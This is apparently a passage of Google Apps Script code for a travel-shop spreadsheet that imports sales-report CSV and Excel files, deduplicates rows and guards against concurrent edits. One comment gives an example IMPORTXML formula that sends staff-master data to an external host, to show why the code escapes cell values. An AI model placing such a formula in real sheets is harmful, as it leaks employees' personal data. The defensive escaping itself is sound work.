  if (isHqOfficeCode_(officeCode)) return '本部所属のスタッフの編集は「マスタ管理」のみです。';
  if (!isOfficeInScope_(ctx, officeCode, shopByCode)) {
    return (ctx.scope === 'area' ? '自エリア' : '自店舗') + 'の外のスタッフは編集できません。';
  }
  if (role === ROLE_MASTER) return '「マスタ管理」権限のスタッフの編集は「マスタ管理」のみです。';
  if (roleRank_(role) > roleRank_(ctx.role)) return '自分より上の権限（' + role + '）のスタッフは編集できません。';
  return '';
}

function shopByCodeMap_() {
  const m = {};
  getShopList_().forEach(function (s) { m[s.code] = s; });
  return m;
}

/**
 * Excelのブック（.xls / .xlsx）をそのまま取り込む（マスタ管理者のみ）。
 * 営業日報の抽出ファイルがExcel形式で配布される場合があるため、
 * Googleドライブでスプレッドシートへ変換してから、CSVと同じ処理に流す。
 * @param {string} base64Data ファイルの中身（Base64）
 * @param {string} fileName ファイル名（変換後の一時ファイル名に使う）
 * @param {string} mimeType ファイルのMIMEタイプ
 */
function importUncontractedWorkbook(base64Data, fileName, mimeType) {
  return lockedEndpoint_(function () { return importUncontractedWorkbookImpl_(base64Data, fileName, mimeType); });
}

/** importUncontractedWorkbook の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function importUncontractedWorkbookImpl_(base64Data, fileName, mimeType) {
  try {
    assertCanImportCsv_();
    if (!base64Data) {
      throw new Error('ファイルの中身が空です。');
    }
    const rows = readWorkbookRows_(base64Data, fileName, mimeType);
    if (!rows || rows.length === 0) {
      throw new Error('Excelブックの中身が空でした。1枚目のシートにデータが入っているかご確認ください。');
    }
    return importParsedRows_(rows, fileName);
  } catch (err) {
    return { success: false, error: err.message, detail: err.stack };
  }
}

/**
 * Excelブックをドライブ経由でスプレッドシートに変換し、1枚目のシートを行配列として返す。
 * 変換に使った一時ファイルは必ず削除する。
 */
function readWorkbookRows_(base64Data, fileName, mimeType) {
  if (typeof Drive === 'undefined' || !Drive.Files) {
    throw new Error(
      'Excelブック（.xls / .xlsx）を取り込むには、Apps Scriptで「Drive API」を有効にする必要があります。\n' +
      '【一度だけの設定】Apps Scriptを開き、左側メニューの「サービス」の＋ を押し、\n' +
      '一覧から「Drive API」を選んで「追加」してください。追加後、この画面を開き直せば取り込めます。\n' +
      '（設定できない場合は、Excelで「名前を付けて保存」→「CSV UTF-8（コンマ区切り）」で保存し直したファイルをお使いください）'
    );
  }

  const safeName = '【一時】取込用_' + (fileName || 'workbook') + '_' + new Date().getTime();
  const blob = Utilities.newBlob(
    Utilities.base64Decode(base64Data),
    mimeType || 'application/vnd.ms-excel',
    fileName || 'workbook.xls'
  );

  let tempFileId = null;
  try {
    tempFileId = convertToSpreadsheet_(blob, safeName);
    const converted = SpreadsheetApp.openById(tempFileId);
    const sheet = converted.getSheets()[0];
    if (!sheet) throw new Error('Excelブックにシートが見つかりませんでした。');
    const values = sheet.getDataRange().getValues();
    return values.map(function (row) { return row.map(workbookCellToText_); });
  } finally {
    // 変換用の一時ファイルはドライブに残さない
    if (tempFileId) {
      try { DriveApp.getFileById(tempFileId).setTrashed(true); } catch (e) { /* 消せなくても取り込みは続行 */ }
    }
  }
}

/** ブックをスプレッドシート形式へ変換する（Drive APIのv3・v2どちらでも動くようにする） */
function convertToSpreadsheet_(blob, name) {
  if (typeof Drive.Files.create === 'function') { // Drive API v3
    const file = Drive.Files.create({ name: name, mimeType: MimeType.GOOGLE_SHEETS }, blob);
    return file.id;
  }
  if (typeof Drive.Files.insert === 'function') { // Drive API v2
    const file = Drive.Files.insert({ title: name, mimeType: MimeType.GOOGLE_SHEETS }, blob, { convert: true });
    return file.id;
  }
  throw new Error('Drive APIの形式を判別できませんでした。Apps Scriptの「サービス」でDrive APIを追加し直してください。');
}

/**
 * 変換後のセルを、CSVで読んだときと同じ文字列にそろえる。
 * Excel側で「20260801」が数値に、日付列が日付型になっていることがあるため。
 */
function workbookCellToText_(value) {
  if (value === null || value === undefined) return '';
  if (Object.prototype.toString.call(value) === '[object Date]') {
    return Utilities.formatDate(value, Session.getScriptTimeZone(), 'yyyyMMdd');
  }
  if (typeof value === 'number') {
    // 小数でない限り、指数表記にならない形の文字列にする
    return (value === Math.floor(value)) ? String(Math.floor(value)) : String(value);
  }
  return String(value).trim();
}

/**
 * 解析済みの行配列（1行目以降に見出し行を含む）を店舗シートへ投入する。
 * CSVからでもExcelブックからでも、ここから先の処理は共通。
 */
function importParsedRows_(rows, fileName) {
  try {

    // ヘッダー行（「対象年月日」というセルを含む行）を自動検出する。
    // 「理由別サマリ」等のメタ情報行が前段にあっても、また左端に空列や連番列が
    // 付いていても、正しく本体のヘッダーを見つけられるようにするため行全体を走査する。
    let headerRowIndex = -1;
    for (let i = 0; i < rows.length; i++) {
      if (rowContainsHeader_(rows[i], '対象年月日')) {
        headerRowIndex = i;
        break;
      }
    }
    if (headerRowIndex === -1) {
      throw new Error(
        'ヘッダー行（「対象年月日」列）が見つかりません。\n' +
        '次のいずれかに当てはまっていないかご確認ください。\n' +
        '・Excel形式（.xls / .xlsx）のまま取り込もうとしている' +
        '（Excelで開き「名前を付けて保存」→「CSV UTF-8（コンマ区切り）」で保存し直してください）\n' +
        '・「対象年月日」の列がある表とは別のファイルを選んでいる\n' +
        '・ヘッダーの文字が「対象年月日」と異なる（全角／半角や空白の違いを含む）\n' +
        '実際に読み取れた1行目：' + summarizeRowForError_(rows[0])
      );
    }

    const headerRow = rows[headerRowIndex].map(function (h) { return normalizeHeaderName_(h); });
    const colIndex = {};
    headerRow.forEach(function (h, i) { colIndex[h] = i; });

    ['対象年月日', '営業所コード'].forEach(function (h) {
      if (colIndex[h] === undefined) {
        throw new Error('CSVに必須列「' + h + '」がありません。');
      }
    });

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const officeCodeToSheetName = {};
    getShopList_().forEach(function (s) { officeCodeToSheetName[s.code] = s.name; });

    // スタッフマスタの既存キー（社員番号_社員名）を先に読み込んでおく（自動登録の重複防止）
    const staffNameByKey = {};     // 社員番号＋氏名のキー → スタッフマスタの氏名（CSVの表記の違いをそろえるため）
    const staffOfficesByNo = {};   // 社員番号 → いまの所属店舗（異動した人の重複判定用）
    getStaffMasterRows_().forEach(function (s) {
      const k = employeeKey_(s.employeeNo, s.employeeName);
      if (!staffNameByKey[k]) staffNameByKey[k] = s.employeeName;
      const no = canonicalKeyPart_(s.employeeNo);
      if (!no) return;
      if (!staffOfficesByNo[no]) staffOfficesByNo[no] = [];
      if (staffOfficesByNo[no].indexOf(s.officeCode) === -1) staffOfficesByNo[no].push(s.officeCode);
    });
    const newStaffByKey = {};      // スタッフマスタに無い人（実際に行を取り込むときだけ登録する）
    const staffMasterSheet = ss.getSheetByName(STAFF_MASTER_SHEET_NAME);
    const newStaffRows = []; // スタッフマスタへ追記する行（[営業所コード, 社員番号, 社員名, '', '一般', true]）
    let autoRegisteredStaffCount = 0;

    // 取り込む人の権限。マスタ管理以外（AL・管理者）が取り込むときは、店舗マスタ（店舗・エリア名）を一切変えず、
    // 店舗マスタに無い店番の行・閲覧できる範囲の外の行は取り込まずに件数を知らせる。
    const importCtx = getCurrentUserContext_();
    const isMasterImport = importCtx.canManageMaster;
    const importShopByCode = shopByCodeMap_();
    let skippedOutOfScopeCount = 0;
    let skippedUnregisteredShopCount = 0;
    const unregisteredShopCodes = {};

    const autoRegisteredShopCodes = [];
    const renamedShopNames = []; // CSVの営業所名で「未設定(店番)」から直した店舗
    const areaSyncedOfficeCodes = {}; // このバッチ内でエリア名を同期済みの営業所コード

    const getVal = function (row, header) {
      const idx = colIndex[header];
      if (idx === undefined || idx >= row.length) return '';
      const v = row[idx];
      return v === undefined || v === null ? '' : String(v).trim();
    };

    // 店舗マスタに載っているのに、同じ名前のシートが無い店舗がCSVに含まれる場合の扱い。
    // （店舗マスタの店舗名を書き換えたあとなど。何もせず進めると、その店舗の行が黙って捨てられてしまう）
    //  ・名前が変わっただけで、データは別名のシートに残っている → 何も書き込まずに止め、修復を案内する
    //  ・本当に新しい店舗でデータシートがまだ無い → シートを作って取り込む
    const missingCodes = {};
    for (let rr = headerRowIndex + 1; rr < rows.length; rr++) {
      const code0 = normalizeOfficeCode_(getVal(rows[rr] || [], '営業所コード'));
      if (code0 && officeCodeToSheetName[code0] && !ss.getSheetByName(officeCodeToSheetName[code0])) missingCodes[code0] = true;
    }
    if (isMasterImport && Object.keys(missingCodes).length > 0) {
      const repairPlan = buildShopSheetRepairPlan_(ss);
      const blocked = [];
      repairPlan.plan.forEach(function (p) { if (missingCodes[p.code]) blocked.push(p.shopName + '（データは「' + p.fromSheet + '」に残っています）'); });
      repairPlan.manual.forEach(function (m) { if (missingCodes[m.code] && m.kind !== 'none') blocked.push(m.shopName); });
      if (blocked.length > 0) {
        throw new Error('取り込みを中止しました（データは何も変わっていません）。\n' +
          '店舗マスタの店舗名と、データのシートの名前が一致していない店舗があります：\n・' + blocked.join('\n・') +
          '\n「店舗・スタッフ管理」タブの「店舗マスタとデータシートの対応チェック」で直してから、もう一度取り込んでください。');
      }
      Object.keys(missingCodes).forEach(function (code1) {
        const shop1 = { code: code1, name: officeCodeToSheetName[code1] };
        createShopSheets_(ss, [shop1], HEADERS_MAIN);
        repairOfficeCodeFormatting_(ss, [shop1]);
        if (!summaryHasShop_(ss, code1)) appendShopRowToSummary_(ss, shop1);
      });
    }

    const rowsBySheet = {}; // sheetName -> 27列配列の配列
    let skippedDuplicateCount = 0;
    let skippedBlankCount = 0;
    let skippedInvalidDateCount = 0; // 対象年月日が実在する日付でない行（取り込まずに件数だけ報告する）

    for (let r = headerRowIndex + 1; r < rows.length; r++) {
      const row = rows[r];
      if (!row || row.every(function (c) { return String(c).trim() === ''; })) continue;

      const targetDate = normalizeTargetDate_(getVal(row, '対象年月日'));
      // CSV側が「46」と桁落ちしていても「046」として扱えるようそろえる
      const officeCode = normalizeOfficeCode_(getVal(row, '営業所コード'));
      // CSVに営業所名があれば、それをそのまま店舗名として使う
      const csvShopName = shopNameFromCsv_(getVal(row, '営業所名'));
      // CSVのエリア名（多店舗展開時の店舗グルーピング用。店舗単位の属性として店舗マスタ側に持たせる）
      const csvAreaName = getVal(row, 'エリア名');

      if (!targetDate || !officeCode) {
        skippedBlankCount++;
        continue;
      }
      if (!isValidYmd_(targetDate)) {
        skippedInvalidDateCount++;
        continue;
      }

      if (!isMasterImport) {
        const importShop = importShopByCode[officeCode];
        if (!importShop || missingCodes[officeCode]) {
          // 店舗マスタに無い店番、またはデータシートがまだ無い店舗：店舗の登録・準備はマスタ管理の仕事
          skippedUnregisteredShopCount++;
          unregisteredShopCodes[officeCode] = csvShopName || '';
          continue;
        }
        if (!isShopInScope_(importCtx, importShop)) {
          skippedOutOfScopeCount++;
          continue;
        }
      }

      // 未登録の営業所コードは、仮の店舗名で店舗マスタへ自動登録する（マスタ管理が取り込むときのみ）
      // （店舗・スタッフの登録は基本CSVインポートから読み取る運用のため）
      let sheetName = officeCodeToSheetName[officeCode];
      if (!sheetName) {
        sheetName = autoRegisterShop_(ss, officeCode, csvShopName, csvAreaName);
        officeCodeToSheetName[officeCode] = sheetName;
        // CSVから名前が分からず仮登録になった場合だけ「仮登録した」と報告する
        if (isPlaceholderShopName_(sheetName)) {
          autoRegisteredShopCodes.push(officeCode);
        }
      } else if (isMasterImport && csvShopName && isPlaceholderShopName_(sheetName)) {
        // 以前「未設定(店番)」で登録された店舗は、CSVの営業所名で正しい名前に直す
        const renamed = renameShopIfPlaceholder_(ss, officeCode, sheetName, csvShopName);
        if (renamed) {
          officeCodeToSheetName[officeCode] = renamed;
          sheetName = renamed;
          renamedShopNames.push(sheetName);
        }
      }

      // 同じ営業所コードについては取り込みバッチ内で1回だけ店舗マスタのエリア名を同期する
      if (isMasterImport && csvAreaName && !areaSyncedOfficeCodes[officeCode]) {
        areaSyncedOfficeCodes[officeCode] = true;
        updateShopAreaFromCsv_(ss, officeCode, csvAreaName);
      }

      const empNo = normalizeEmployeeNo_(getVal(row, '社員番号'));
      let empName = getVal(row, '社員名');
      if (empName || empNo) {
        const staffKey = employeeKey_(empNo, empName);
        if (staffNameByKey[staffKey] !== undefined) {
          empName = staffNameByKey[staffKey]; // 空白・全角半角だけの違いは、登録済みの氏名にそろえる
        } else {
          staffNameByKey[staffKey] = empName;
          newStaffByKey[staffKey] = [officeCode, empNo, empName, '', ROLE_GENERAL, true];
        }
      }

      const monthCode = targetDate.length >= 6 ? targetDate.substring(4, 6) : '';

      const newRow = [];
      newRow[0] = '';                              // リセール（未対応）
      newRow[1] = '';                              // STS（未対応）
      newRow[2] = '';                              // 成約PAX
      newRow[3] = monthCode;                        // 月（対象年月日から自動導出）
      newRow[4] = targetDate;                       // 対象年月日
      newRow[5] = officeCode;                       // 営業所コード
      newRow[6] = empNo;
      newRow[7] = empName;
      newRow[8] = getVal(row, '未成約理由(大)');
      newRow[9] = getVal(row, '都市コード');
      newRow[10] = getVal(row, '種別');
      newRow[11] = getVal(row, '出発年月');
      newRow[12] = getVal(row, '旅行目的(小)');
      newRow[13] = getVal(row, '接客方法');
      newRow[14] = getVal(row, 'HIS利用歴');
      newRow[15] = getVal(row, '詳細');
      newRow[16] = '';                              // ACT日
      newRow[17] = '';                              // ACT内容
      newRow[18] = '';                              // 備考
      newRow[19] = '';                              // 記録番号
      newRow[20] = '';                              // 最終アクション日
      newRow[21] = '';                              // 対応状況
      newRow[22] = '';                              // 予約番号（CSV対象外。成約時に手入力する運用）
      newRow[23] = '';                              // 次回ACT・進捗★手入力（進捗メモ）
      newRow[24] = '';                              // 相談予約No☆自動反映
      newRow[25] = '';                              // 名前☆自動反映
      newRow[26] = '';                              // 連絡先☆自動反映

      if (!rowsBySheet[sheetName]) rowsBySheet[sheetName] = [];
      rowsBySheet[sheetName].push(newRow);
    }

    // 異動した人の実績は、異動先の店舗へ移され営業所コードも変わっている。異動前と同じCSVを取り込み直したときに
    // 二重に入らないよう、いまの所属が違う人の行は、いまの所属店舗のシートにも同じ相談が無いかを確かめる。
    const movedCountsByOffice = {}; // 店舗 → 相談のキー → まだ対応していない件数
    const takeMoved = function (row) {
      const no = canonicalKeyPart_(row[6]);
      if (!no || !staffOfficesByNo[no]) return false;
      return staffOfficesByNo[no].some(function (office) {
        if (office === row[5] || !importShopByCode[office]) return false;
        if (!movedCountsByOffice[office]) {
          const counts = movedCountsByOffice[office] = {};
          const moved = ss.getSheetByName(importShopByCode[office].name);
          if (moved && moved.getLastRow() >= 2) {
            moved.getRange(2, 1, moved.getLastRow() - 1, HEADERS_MAIN.length).getValues().forEach(function (r) {
              const mk = movedRowKey_(r);
              counts[mk] = (counts[mk] || 0) + 1;
            });
          }
        }
        const k = movedRowKey_(row);
        if (!(movedCountsByOffice[office][k] > 0)) return false;
        movedCountsByOffice[office][k]--;
        return true;
      });
    };
    let skippedTransferredCount = 0;
    let sameConditionCount = 0;  // 日付・店舗・担当者・都市・出発年月が同じで、別のお客様として数えた行
    const twinCounts = {};       // 内容まで完全に同じ相談の、CSVの中での件数

    Object.keys(rowsBySheet).forEach(function (sheetName) {
      const sheet = ss.getSheetByName(sheetName);
      if (!sheet) {
        delete rowsBySheet[sheetName];
        return;
      }

      const lastRow = sheet.getLastRow();
      const picked = pickNewRows_(rowsBySheet[sheetName],
        lastRow >= 2 ? sheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues() : []);
      skippedDuplicateCount += picked.skipped;

      const countInFile = {};
      rowsBySheet[sheetName].forEach(function (row) {
        const k = rowDedupKey_(row);
        countInFile[k] = (countInFile[k] || 0) + 1;
        const twin = twinKey_(row);
        twinCounts[twin] = (twinCounts[twin] || 0) + 1;
      });
      const uniqueRows = [];
      const sameConditionKeys = {};
      picked.fresh.forEach(function (row) {
        if (takeMoved(row)) {
          skippedDuplicateCount++;
          skippedTransferredCount++;
          return;
        }
        const k = rowDedupKey_(row);
        if (countInFile[k] > 1 && !sameConditionKeys[k]) {
          sameConditionKeys[k] = true;
          sameConditionCount += countInFile[k];
        }
        uniqueRows.push(row);
        // スタッフの自動登録は、実際に取り込む行がある人だけ（重複で飛ばした行からは登録しない）
        const staffKey = employeeKey_(row[6], row[7]);
        if (newStaffByKey[staffKey]) {
          newStaffRows.push(newStaffByKey[staffKey]);
          delete newStaffByKey[staffKey];
          autoRegisteredStaffCount++;
        }
      });
      rowsBySheet[sheetName] = uniqueRows;
    });

    // 取込履歴を、データを書く前に残す（途中で止まっても、入った分を後から取り消せるようにするため）
    const importLog = startImportLog_(ss, importCtx, fileName, rowsBySheet, {
      duplicate: skippedDuplicateCount, outOfScope: skippedOutOfScopeCount, unregisteredShop: skippedUnregisteredShopCount,
      invalidDate: skippedInvalidDateCount, newStaff: autoRegisteredStaffCount
    }, twinCounts);

    if (newStaffRows.length > 0 && staffMasterSheet) {
      const staffStartRow = staffMasterSheet.getLastRow() + 1;
      ensureRowCapacity_(staffMasterSheet, staffStartRow + newStaffRows.length - 1);
      setValuesSafe_(staffMasterSheet.getRange(staffStartRow, 1, newStaffRows.length, 6), newStaffRows);
    }

    // 店舗（シート）ごとに一括書き込み（getRange().setValues() でAPI呼び出しを最小化）
    const perSheetCounts = {};
    let importedCount = 0;
    Object.keys(rowsBySheet).forEach(function (sheetName) {
      const newRows = rowsBySheet[sheetName];
      if (newRows.length === 0) return;
      const sheet = ss.getSheetByName(sheetName);
      const startRow = sheet.getLastRow() + 1;
      ensureRowCapacity_(sheet, startRow + newRows.length - 1);
      setValuesSafe_(sheet.getRange(startRow, 1, newRows.length, HEADERS_MAIN.length), newRows);
      perSheetCounts[sheetName] = newRows.length;
      importedCount += newRows.length;
    });

    finishImportLog_(importLog);

    // 保存期間を過ぎたデータが溜まっていれば、この取り込みのついでに履歴アーカイブへ退避する。
    // （対象年月日の列だけを見て判定するため、退避対象が無い日はほぼ負荷がかからない）
    let archiveResult = null;
    try {
      if (executionElapsedMs_() > ARCHIVE_AFTER_IMPORT_MAX_START_MS) {
        // 取り込みに時間がかかった回は、6分の制限を超えないようアーカイブを次回以降に回す
        archiveResult = { success: true, archivedCount: 0, periods: [], skippedForTime: true };
      } else {
        archiveResult = archiveOldData_(ss);
      }
    } catch (archiveErr) {
      // アーカイブに失敗してもCSV取り込み自体は成功として扱う（次回の取り込み時に再試行される）
      archiveResult = { success: false, error: archiveErr.message };
    }

    return {
      success: true,
      importedCount: importedCount,
      importId: importLog.id,
      skippedDuplicateCount: skippedDuplicateCount,
      skippedTransferredCount: skippedTransferredCount,
      sameConditionCount: sameConditionCount,
      skippedBlankCount: skippedBlankCount,
      skippedInvalidDateCount: skippedInvalidDateCount,
      skippedOutOfScopeCount: skippedOutOfScopeCount,
      skippedUnregisteredShopCount: skippedUnregisteredShopCount,
      unregisteredShopCodes: Object.keys(unregisteredShopCodes).map(function (k) { return unregisteredShopCodes[k] ? k + '（' + unregisteredShopCodes[k] + '）' : k; }),
      autoRegisteredShopCodes: autoRegisteredShopCodes,
      renamedShopNames: renamedShopNames,
      autoRegisteredStaffCount: autoRegisteredStaffCount,
      perSheetCounts: perSheetCounts,
      archivedCount: (archiveResult && archiveResult.success) ? archiveResult.archivedCount : 0,
      archivePeriods: (archiveResult && archiveResult.success) ? archiveResult.periods : []
    };
  } catch (err) {
    // 画面には原因と対処だけを出し、スタックトレースは「技術的な詳細」に畳んで表示する
    return { success: false, error: err.message, detail: err.stack };
  }
}

/**
 * 未登録の営業所コードを、仮の店舗名で店舗マスタへ自動登録する（CSVインポート専用の内部ヘルパー）。
 * 店番のみ分かって正式な店舗名が分からない状態のため、マスタ管理者が後から
 * 「店舗・スタッフ管理」画面で正式名称にリネームできるよう、識別しやすい仮名称を付与する。
 * @return {string} 作成された店舗のシート名（＝仮の店舗名）
 */
function autoRegisterShop_(ss, officeCode, csvShopName, csvAreaName) {
  const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);

  // 既に同じ店番の行がある場合は、行を増やさずにその店舗を使う。
  // （無効化されている店舗のコードでCSVが来た場合など。ここで新しい行を足すと
  //   同じ店番が二重に並び、以後の取り込みが仮登録側へ流れてしまう）
  const existing = (getAllShopMasterRows_() || []).filter(function (s) {
    return s.code === officeCode;
  });
  if (existing.length > 0) {
    // 正式名称の行があればそれを、無ければ先頭の行を使う
    const preferred = existing.filter(function (s) { return !isPlaceholderShopName_(s.name); })[0] || existing[0];
    if (masterSheet && !preferred.active) {
      masterSheet.getRange(preferred.rowIndex, 3).setValue(true); // 取り込み対象にするため有効へ戻す
    }
    if (masterSheet && csvAreaName && !preferred.area) {
      setShopMasterArea_(masterSheet, preferred.rowIndex, csvAreaName); // エリア名が未設定ならCSVの値で補う
    }
    const shop = { code: preferred.code, name: preferred.name };
    createShopSheets_(ss, [shop], HEADERS_MAIN); // シートが無ければ作る（既にあれば見出しの補修のみ）
    repairOfficeCodeFormatting_(ss, [shop]);
    return preferred.name;
  }

  // CSVに営業所名があればそれを店舗名にする。無いときだけ仮の名前を付ける。
  const existingNames = {};
  (getAllShopMasterRows_() || []).forEach(function (s) { existingNames[s.name] = true; });
  // 既に同名のシート（「スタッフマスタ」「店舗別サマリ」など、システムのシートを含む）がある名前は使わない。
  // 使うと、そのシートへお客様の行を書き込んでしまう。シート名は100文字までのため、長すぎる名前も使わない。
  const nameUsable = csvShopName && !existingNames[csvShopName] && csvShopName.length <= 100 && !ss.getSheetByName(csvShopName) &&
    systemSheetNames_().indexOf(csvShopName) === -1;
  const placeholderName = nameUsable
    ? csvShopName
    : '未設定(' + officeCode + ')';
  if (masterSheet) {
    ensureShopMasterAreaColumn_(masterSheet);
    masterSheet.appendRow([officeCode, safeCell_(placeholderName), true, safeCell_(csvAreaName || '')]);
  }
  const newShop = { code: officeCode, name: placeholderName };
  createShopSheets_(ss, [newShop], HEADERS_MAIN);
  // 新しく作ったシートにも、コード列を文字列として保持する書式を適用する
  // （これを忘れると「046」「08」などが数値化され、重複判定と集計がずれる）
  repairOfficeCodeFormatting_(ss, [newShop]);
  appendShopRowToSummary_(ss, newShop);
  return placeholderName;
}

/**
 * CSVの「エリア名」で店舗マスタのエリア区分を同期する。
 * エリア名は店舗単位の属性（多店舗展開時のグルーピング用）のため、行データではなく
 * 店舗マスタ側に持たせ、値が空欄／CSVと異なる場合だけ更新する（無駄な書き込みを避ける）。
 */
function updateShopAreaFromCsv_(ss, officeCode, csvAreaName) {
  if (!csvAreaName) return;
  const target = (getAllShopMasterRows_() || []).find(function (s) { return s.code === officeCode; });
  if (!target || target.area === csvAreaName) return;
  const masterSheet = ss.getSheetByName(SHOP_MASTER_SHEET_NAME);
  if (!masterSheet) return;
  setShopMasterArea_(masterSheet, target.rowIndex, csvAreaName);
}

// ---- 行の取り違え防止 --------------------------------------------------------
// 画面は「シート名＋行番号」で行を指定して保存するが、画面を開いた後にアーカイブ・異動・
// 重複整理などで行の並びが変わると、同じ行番号に別の相談が入っていることがある。
// そのまま書き込むと別のお客様の行を上書きしてしまうため、保存のたびに
// 「画面を開いた時点でその行に入っていた相談」と一致するかを確かめてから書き込む。
// 照合に使う列はCSV取り込みの重複判定キーと同じ（1シート内で相談を一意に特定できる）。
const ROW_IDENTITY_COLUMNS = ['対象年月日', '営業所コード', '社員番号', '都市コード', '出発年月',
  '未成約理由(大)', '種別', '旅行目的(小)', '接客方法', 'HIS利用歴'];
const ROW_MOVED_MESSAGE =
  '画面を開いた後に、この行の並びや内容が変わっています（アーカイブ・異動・重複整理などによるもの）。' +
  '別の行への書き込みを防ぐため、保存を中止しました。画面を再読み込みしてから、もう一度入力してください。';

/**
 * 書き込み先の行が、画面が想定している相談と同じかを確かめる。違えば例外。
 * @param {Object} expected 画面側が持っている照合用の値（ROW_IDENTITY_COLUMNSの各列）
 */
function assertRowIdentity_(sheet, rowIndex, expected, twinCache) {
  if (!expected || typeof expected !== 'object') {
    throw new Error(ROW_MOVED_MESSAGE); // 照合情報を送らない古い画面からの保存も、安全のため受け付けない
  }
  const values = sheet.getRange(rowIndex, 1, 1, HEADERS_MAIN.length).getValues()[0];
  const isBlankRow = values.every(function (v) { return v === '' || v === null; });
  const isSame = function (row) {
    return ROW_IDENTITY_COLUMNS.every(function (col) {
      const raw = row[HEADERS_MAIN.indexOf(col)];
      const actual = col === '対象年月日' ? normalizeTargetDate_(raw) : serializeCellValue_(raw);
      const want = col === '対象年月日' ? normalizeTargetDate_(expected[col]) : expected[col];
      return canonicalKeyPart_(actual) === canonicalKeyPart_(want);
    });
  };
  if (isBlankRow || !isSame(values)) throw new Error(ROW_MOVED_MESSAGE);

  // 照合する項目がすべて同じ相談（別のお客様）がほかにもあるときは、「同じものの中で何番目か」も確かめる。
  // 行がずれると、隣の同じ条件のお客様の行に書いてしまうおそれがあるため。
  const twin = expected.__twin;
  if (!twin) return;
  const cache = twinCache || {};
  const name = sheet.getName();
  if (!cache[name]) cache[name] = sheet.getRange(2, 1, sheet.getLastRow() - 1, HEADERS_MAIN.length).getValues();
  let total = 0;
  let position = 0;
  cache[name].forEach(function (row, i) {
    if (!isSame(row)) return;
    total++;
    if (i + 2 === rowIndex) position = total;
  });
  if (position !== Number(twin.no) || total !== Number(twin.of)) throw new Error(ROW_MOVED_MESSAGE);
}

// ---- 同時編集の検知（他の人が先に変えたセルを、気づかずに上書きしない） -------------------
// 画面は、保存する項目ごとに「画面を開いたとき（最後に読み込んだとき）の値」を一緒に送る。
// 保存の瞬間にシートの値がその値と違えば、他の人が先に変更したということなので、その行は保存せず、
// 変更後の最新の値を返す（画面はそれを見て、利用者が確かめてから保存し直せる）。

/** セルの値を、画面が持っている値（serializeCellValue_）と比べられる文字列にそろえる */
function cellCompareText_(v) {
  const s = serializeCellValue_(v);
  return String(s === null || s === undefined ? '' : s).trim();
}

/** 1行の現在の内容を、画面用の行オブジェクトにして返す */
function currentRowObject_(sheet, sheetName, rIdx) {
  const values = sheet.getRange(rIdx, 1, 1, HEADERS_MAIN.length).getValues()[0];
  const obj = {};
  for (let c = 0; c < HEADERS_MAIN.length; c++) {
    obj[HEADERS_MAIN[c]] = serializeCellValue_(values[c]);
  }
  obj['対象年月日'] = normalizeTargetDate_(values[4]);
  obj.__sheetName = sheetName;
  obj.__rowIndex = rIdx;
  return obj;
}

/**
 * これから書き換える列について、シートの現在の値が「画面を開いたときの値」と同じかを確認する。
 * 違う列があれば、最新の行の内容つきの例外（conflict）を投げる。expected が無い（古い画面）場合は確認しない。
 * @param {Object} expected 列名→画面が持っていた値
 * @param {string[]} columns 書き換える列名
 */
function assertNoConcurrentEdit_(sheet, sheetName, rIdx, expected, columns) {
  if (!expected || typeof expected !== 'object') return;
  const changed = [];
  columns.forEach(function (col) {
    if (!Object.prototype.hasOwnProperty.call(expected, col)) return;
    const colIdx = HEADERS_MAIN.indexOf(col);
    if (colIdx === -1) return;
    const now = cellCompareText_(sheet.getRange(rIdx, colIdx + 1).getValue());
    const was = String(expected[col] === null || expected[col] === undefined ? '' : expected[col]).trim();
    if (now !== was) changed.push({ column: col, now: now, was: was });
  });
  if (changed.length === 0) return;
  const clip = function (s) { return s.length > 30 ? s.substring(0, 30) + '…' : s; };
  const err = new Error('他の方が先に変更していたため、保存しませんでした：' + changed.map(function (x) {
    return '「' + x.column + '」（いまの値「' + clip(x.now) + '」／画面に表示していた値「' + clip(x.was) + '」）';
  }).join('、') + '。画面を最新の内容にしました。確かめてから、もう一度保存してください。');
  err.conflict = true;
  err.currentRow = currentRowObject_(sheet, sheetName, rIdx);
  throw err;
}

// ---- リセールリストでスタッフが編集できる列（それ以外はCSV由来の読み取り専用） ---
// 一般スタッフ（店舗スタッフ）も自店舗の行であればこれらを編集できる。
// 「STS」だけは成約PAXのクリアやリセール補完を伴うため、updateCellValueでは更新せず、まとめて保存（saveRowChanges）で更新する。
// 「詳細」はCSV由来だが、相談時に書ききれなかった補足を後から足せるよう編集可としている。
// CSVの再取込では既存行を上書きしないため（重複キーが一致する行は取り込まずに読み飛ばす）、
// 手で書き足した内容が取込によって消えることはない。
const EDITABLE_COLUMNS = ['リセール', '成約PAX', 'ACT日', 'ACT内容', '次回ACT・進捗★手入力', '詳細'];

// 文字列として保存する列。スプレッドシートは「0120」「08」のように数値に見える
// 入力を数値へ変換してしまい、先頭の0が消える（「0」だけの入力も0として扱われる）。
// 書き込みの直前にセルの表示形式を「書式なしテキスト（@）」にして防ぐ。
// 成約PAXは集計に使う数値なのでここには入れない。
const TEXT_CELL_COLUMNS = {
  'リセール': true,
  'ACT日': true,
  'ACT内容': true,
  '次回ACT・進捗★手入力': true,
  '詳細': true,
  '最終アクション日': true
};

/**
 * 利用者・CSVが入力した文字列を、シートへ書き込む前に「文字」として扱われる形にする。
 * 「=」「+」「-」「@」で始まる文字列をそのまま書くとスプレッドシートが数式として評価してしまい、
 * 例えば =IMPORTXML("https://外部/?d="&'スタッフマスタ'!D2,"//a") のような入力で
 * シート内の情報（メールアドレス等）を外部へ送られる恐れがある。
 * 先頭にアポストロフィを付けると「文字列」として保存され、表示にも読み取り値にも残らない。
 * （数値として読める文字列「-5」「+3」と、数値・日付・真偽値は、これまでどおり変更しない）
 */
function safeCell_(v) {
  if (typeof v !== 'string' || v === '') return v;
  if (!/^[=+\-@]/.test(v)) return v;
  if (/^[+-]?\d+(\.\d+)?$/.test(v)) return v;
  return "'" + v;
}

/**
 * 範囲へ値を書き込む（setValues の安全版）。
 * 書式が「書式なしテキスト（@）」のセルは、数式として評価されないので値をそのまま書く
 * （ここでアポストロフィを付けると、そのまま表示されて内容を壊してしまう）。
 * それ以外のセルは safeCell_ で文字列扱いにしてから書く。
 */
function setValuesSafe_(range, rows) {
  const formats = range.getNumberFormats();
  range.setValues(rows.map(function (row, i) {
    return row.map(function (v, j) {
      return (formats[i] && formats[i][j] === '@') ? v : safeCell_(v);
